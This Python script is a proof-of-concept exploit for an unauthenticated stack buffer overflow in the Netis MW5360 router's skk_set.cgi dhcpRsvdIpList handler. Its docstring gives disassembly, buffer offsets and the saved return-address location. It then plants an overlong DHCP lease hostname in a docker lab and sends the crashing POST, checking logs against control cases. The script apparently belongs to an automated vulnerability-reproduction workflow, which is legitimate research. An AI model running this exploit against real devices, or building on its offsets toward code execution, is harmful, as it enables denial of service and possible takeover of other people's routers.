#!/usr/bin/env python3
"""VULN-mw5360-48 — Netis Systems MW5360 V1.0.1.7563 unauthenticated stack
buffer overflow in skk_set.cgi via the dhcpRsvdIpList handler reading
/var/tmp/dnsmasq.leases (dhcpRsvdIpList 0x417104).  CWE-121 -> SIGSEGV.

Reachability (netis.cgi.mips, MIPS32-LE, base 0x400000):

  POST /cgi-bin/skk_set.cgi  mode_name=skk_set&dhcpRsvdIpList=keep_all
    -> skk_set 0x419790 -> loop_set 0x4193b4 (CGI_SET_FUNC_MAP 0x43b2a0,
       entry 0x43b32c name "dhcpRsvdIpList", f1 0x417104)
    -> dhcpRsvdIpList 0x417104

  00417104  addiu $sp, $sp, -0x200      ; frame 0x200: $ra @$fp+0x1fc, $fp @$fp+0x1f8
  004171b0..004171c8  fopen("/var/tmp/dnsmasq.leases", "r")
  0041737c..00417390  fgets($fp+0x34, 0x100, f)           ; per lease line
  00417214  sscanf($fp+0x34, "%*d %s %s %s %*d",           ; fmt 0x427d4c, NO widths
                   $fp+0x144, $fp+0x134, $fp+0x15c)        ; 3rd %s = hostname
  0041726c  memset($fp+0x19c, 0, 0x40)
  0041727c  strlen($fp+0x15c)
  0041729c  Base64encode($fp+0x19c, $fp+0x15c, strlen(...))  ; 0x40-byte buffer
  ...
  004172c4..00417318  sprintf($fp+0x34, "%scomment=%s&", $fp+0x34, $fp+0x19c)
                      sprintf($fp+0x34, "%sipAddr=%s&", ...)
  00417350  parse_CGI_encoded($fp+0x1dc, $fp+0x34)
  00417364  setTblList(params, entry)

The lease hostname lands in the 0x40-byte stack buffer at $fp+0x15c via an
unbounded `%s` (no field width) and is then base64-encoded into the 0x40-byte
buffer at $fp+0x19c.  A hostname longer than the slot (>= 60 bytes is already
enough to corrupt the param list at $fp+0x1dc; longer reaches saved $fp/$ra at
$fp+0x1f8/$fp+0x1fc) crashes the CGI (SIGSEGV; the CGI's own segv_handler
writes "./skk_set.cgi(segv_handler+0x40)[0x4071d0]" to /var/log/boa.log).

Precondition: /var/tmp/dnsmasq.leases must exist and contain a lease line with
a long hostname.  On the device that file is written by dnsmasq from DHCP
client lease data (DHCP option 12 hostname of a LAN client).  The qemu-user lab
runs no dnsmasq, so the file does not exist there and the handler returns
success without touching it; the PoC writes the leases file itself (control:
short hostname; trigger: 200-byte hostname) through `docker exec`.  This
lab-only seeding emulates the precondition and is stated in the report.

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line; login_flag=0;
  2. control A: no /var/tmp/dnsmasq.leases in a fresh container ->
     POST dhcpRsvdIpList=keep_all -> ["SUCCESS"], no segv;
  3. control B: lease line with hostname "host1" (short) -> ["SUCCESS"], no segv;
  4. trigger: lease line with a 200-byte hostname ->
     HTTP 200 with an EMPTY body and boa.log gains
     "./skk_set.cgi(segv_handler+0x40)[0x4071d0]";
  5. boa is still alive: GET /login.html -> 200.

Usage:
    python3 poc/vuln-mw5360-48-stkof-dhcprsvd-sscanf.py --target http://127.0.0.1:56605
"""
import argparse
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_SET_MARK = "skk_set.cgi(segv_handler"
LEASES = "/var/tmp/dnsmasq.leases"
SHORT_HOST = "host1"
LONG_HOST = "A" * 200
LEASE_FMT = "0 02:11:22:33:44:55 192.168.1.100 %s *\n"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    out = (r.stdout or b"").decode("utf-8", "replace")
    for line in out.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=20)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def write_leases(container, hostname):
    """Lab helper: write one /var/tmp/dnsmasq.leases line (hostname as 3rd field)."""
    line = LEASE_FMT % hostname
    # single-quoted printf argument: hostname is 'A'*N or "host1" (no quoting chars)
    script = "printf '%s' > %s" % (line, LEASES)
    rc, out = dexe(container, script)
    return rc == 0, out[:200]


def rm_leases(container):
    dexe(container, "rm -f %s" % LEASES)


def lease_check(container):
    _, out = dexe(container, "wc -c %s 2>/dev/null" % LEASES)
    return out.strip()


def dhcp_rsvd_post(base, timeout=20):
    data = urllib.parse.urlencode({
        "mode_name": "skk_set",
        "dhcpRsvdIpList": "keep_all",
    }).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def json_field(body, key):
    m = re.search(r'"' + re.escape(key) + r'"\s*:\s*"([^"]*)"', body)
    return m.group(1) if m else None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline ---------------------------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0,
               f"segv_count={n0}")

    st, body = http_request(f"{base}{STATE_QUERY}")
    lf = json_field(body, "login_flag") or "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 2. control A: no leases file in the fresh container ----------------
    rm_leases(container)
    st, body = dhcp_rsvd_post(base)
    checks.add("control A: no /var/tmp/dnsmasq.leases (fresh lab) -> "
               "dhcpRsvdIpList=keep_all POST returns [\"SUCCESS\"], no crash",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:60]!r}")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control A: no segv_handler added", n1 == n0, f"segv_count {n0}->{n1}")

    # --- 3. control B: lease line with a SHORT hostname ---------------------
    ok, msg = write_leases(container, SHORT_HOST)
    checks.add("lab seeding: leases file with short hostname '%s' written (%s)" % (SHORT_HOST, lease_check(container)),
               ok, msg)
    st, body = dhcp_rsvd_post(base)
    checks.add("control B: lease hostname '%s' (short) -> [\"SUCCESS\"], in-slot" % SHORT_HOST,
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:60]!r}")
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    checks.add("control B: short hostname adds no segv_handler to boa.log",
               n2 == n1, f"segv_count {n1}->{n2}")

    # --- 4. trigger: lease hostname = 200 bytes -----------------------------
    ok, msg = write_leases(container, LONG_HOST)
    checks.add("lab seeding: leases file with %d-byte hostname written (%s)" % (len(LONG_HOST), lease_check(container)),
               ok, msg)
    st, body = dhcp_rsvd_post(base)
    checks.add("trigger: lease hostname = 'A'*%d -> HTTP 200 with an EMPTY body "
               "(CGI dies mid-request)" % len(LONG_HOST),
               st == 200 and body.strip() == "",
               f"HTTP {st} body={body[:60]!r}")
    log3 = boa_log(container)
    n3 = log3.count("segv_handler")
    tail = " | ".join(log3.strip().splitlines()[-2:])
    checks.add("trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV)",
               n3 > n2 and SEGV_SET_MARK in log3,
               f"segv_count {n2}->{n3} tail={tail[:240]}")

    # --- 5. boa is still alive -----------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200,
               f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi dhcpRsvdIpList=keep_all with "
          "/var/tmp/dnsmasq.leases holding a 200-byte hostname -> HTTP 200 empty body, "
          "boa.log gains './skk_set.cgi(segv_handler+0x40)[0x4071d0]' (dhcpRsvdIpList "
          "0x417104: sscanf \"%*d %s %s %s %*d\" hostname into $fp+0x15c no width + "
          "Base64encode into 0x40-byte $fp+0x19c, saved $ra at $fp+0x1fc); "
          "controls: no leases file and short hostname 'host1' -> [\"SUCCESS\"] no segv; "
          "login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
